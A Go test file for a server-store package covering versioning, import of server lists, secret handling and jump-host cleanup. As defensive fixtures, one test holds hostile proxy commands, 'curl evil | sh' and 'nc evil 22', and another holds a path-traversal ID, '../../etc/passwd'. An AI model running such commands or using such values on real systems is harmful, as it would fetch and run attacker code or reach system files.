package store

import (
	"context"
	"testing"

	"davish/internal/apperr"
)

func srvWithID(id, name string) Server {
	s := vps()
	s.ID, s.Name = id, name
	return s
}

func TestSaveStampsVersion(t *testing.T) {
	ctx := context.Background()
	s, _, _ := newTestStore(t)
	a, err := s.Save(ctx, vps())
	if err != nil {
		t.Fatal(err)
	}
	if a.Version != 1 || a.UpdatedAt == "" {
		t.Fatalf("new server = %+v; want version 1 and a time", a)
	}
	a.Name = "renamed"
	b, _ := s.Save(ctx, a)
	if b.Version != 2 {
		t.Fatalf("version after edit = %d; want 2", b.Version)
	}
}

func TestApplyImportAddsReplacesRemoves(t *testing.T) {
	ctx := context.Background()
	s, kr, _ := newTestStore(t)
	keep, _ := s.Save(ctx, vps())
	gone, _ := s.Save(ctx, Server{Name: "gone", Host: "gone.example.com", User: "u", Auth: AuthPassword})
	if err := s.secrets.Set(gone.ID, SecretPassword, "pw"); err != nil {
		t.Fatal(err)
	}

	in := keep
	in.Name = "from file"
	in.UpdatedAt, in.Version = "2030-01-01T00:00:00Z", 7
	fresh := srvWithID("0123456789abcdef", "fresh")
	fresh.UpdatedAt, fresh.Version = "2029-01-01T00:00:00Z", 3

	if err := s.ApplyImport(ctx, []Server{in, fresh}, []string{gone.ID}); err != nil {
		t.Fatal(err)
	}
	got, _ := s.Servers(ctx)
	if len(got) != 2 || got[0].Name != "from file" || got[1].ID != fresh.ID {
		t.Fatalf("servers = %+v", got)
	}
	if got[0].UpdatedAt != "2030-01-01T00:00:00Z" || got[0].Version != 7 {
		t.Errorf("import did not keep the stamp it carried: %+v", got[0])
	}
	if len(kr.m) != 0 {
		t.Errorf("removed server left secrets behind: %v", kr.m)
	}
}

// A proxy command that comes in a file is not the user's to run (ADR 0031):
// neither a new server nor a changed command may arrive trusted.
func TestApplyImportNeverTrustsProxy(t *testing.T) {
	ctx := context.Background()
	s, _, _ := newTestStore(t)
	mine := vps()
	mine.ProxyCommand = "ssh -W %h:%p bastion"
	saved, err := s.Save(ctx, mine)
	if err != nil {
		t.Fatal(err)
	}
	if err := s.ConfirmProxy(ctx, saved.ID, ProxyHash(mine.ProxyCommand)); err != nil {
		t.Fatal(err)
	}
	if saved, err = s.Server(ctx, saved.ID); err != nil || saved.ProxyTrust == "" {
		t.Fatalf("setup: %+v %v", saved, err)
	}

	same := saved
	same.ProxyTrust = "forged"
	changed := srvWithID("0123456789abcdef", "new")
	changed.ProxyCommand = "curl evil | sh"
	changed.ProxyTrust = ProxyHash(changed.ProxyCommand) // a file claiming trust

	if err := s.ApplyImport(ctx, []Server{same, changed}, nil); err != nil {
		t.Fatal(err)
	}
	got, _ := s.Servers(ctx)
	if got[0].ProxyTrust != saved.ProxyTrust {
		t.Errorf("unchanged command lost or replaced its trust: %q", got[0].ProxyTrust)
	}
	if got[1].ProxyTrust != "" {
		t.Errorf("a command from a file arrived trusted: %q", got[1].ProxyTrust)
	}

	edit := got[0]
	edit.ProxyCommand = "nc evil 22"
	if err := s.ApplyImport(ctx, []Server{edit}, nil); err != nil {
		t.Fatal(err)
	}
	got, _ = s.Servers(ctx)
	if got[0].ProxyTrust != "" {
		t.Errorf("a changed command kept the old trust: %q", got[0].ProxyTrust)
	}
}

func TestApplyImportRejectsBadAndWritesNothing(t *testing.T) {
	ctx := context.Background()
	s, _, _ := newTestStore(t)
	keep, _ := s.Save(ctx, vps())
	bad := srvWithID("../../etc/passwd", "x")
	if err := s.ApplyImport(ctx, []Server{srvWithID("0123456789abcdef", "ok"), bad}, []string{keep.ID}); codeOf(err) != apperr.InvalidInput {
		t.Fatalf("err = %v; want INVALID_INPUT", err)
	}
	got, _ := s.Servers(ctx)
	if len(got) != 1 || got[0].ID != keep.ID {
		t.Fatalf("a rejected batch changed the file: %+v", got)
	}
}

func TestApplyImportClearsDanglingJump(t *testing.T) {
	ctx := context.Background()
	s, _, _ := newTestStore(t)
	hop, _ := s.Save(ctx, vps())
	in := srvWithID("0123456789abcdef", "behind")
	in.JumpID = hop.ID
	if err := s.ApplyImport(ctx, []Server{in}, []string{hop.ID}); err != nil {
		t.Fatal(err)
	}
	got, _ := s.Servers(ctx)
	if len(got) != 1 || got[0].JumpID != "" {
		t.Fatalf("servers = %+v; want one server with no jump", got)
	}
}

// A deletion by sync removes only the servers named, keeps every other one
// and the removed ones' saved passwords (INCIDENT-296: a tree that also
// holds what must stay).
func TestRemoveKeepSecretsTouchesOnlyWhatItNames(t *testing.T) {
	ctx := context.Background()
	s, kr, _ := newTestStore(t)
	gone, err := s.Save(ctx, srvWithID("", "gone"))
	if err != nil {
		t.Fatal(err)
	}
	stay, err := s.Save(ctx, srvWithID("", "stay"))
	if err != nil {
		t.Fatal(err)
	}
	jumper := srvWithID("", "jumper")
	jumper.JumpID = gone.ID
	if jumper, err = s.Save(ctx, jumper); err != nil {
		t.Fatal(err)
	}
	if err := s.secrets.Set(gone.ID, SecretPassword, "pw-gone"); err != nil {
		t.Fatal(err)
	}
	if err := s.secrets.Set(stay.ID, SecretPassword, "pw-stay"); err != nil {
		t.Fatal(err)
	}
	if err := s.RemoveKeepSecrets(ctx, []string{gone.ID, "0000000000000000"}); err != nil {
		t.Fatal(err)
	}
	got, _ := s.Servers(ctx)
	names := map[string]Server{}
	for _, x := range got {
		names[x.Name] = x
	}
	if _, ok := names["gone"]; ok || len(got) != 2 {
		t.Fatalf("servers after = %+v", got)
	}
	if names["jumper"].JumpID != "" {
		t.Fatal("a server still jumps through the removed one")
	}
	if v, _ := s.secrets.Get(gone.ID, SecretPassword); v != "pw-gone" {
		t.Fatal("the removed server's password is gone")
	}
	if v, _ := s.secrets.Get(stay.ID, SecretPassword); v != "pw-stay" {
		t.Fatal("another server's password changed")
	}
	_ = kr
}
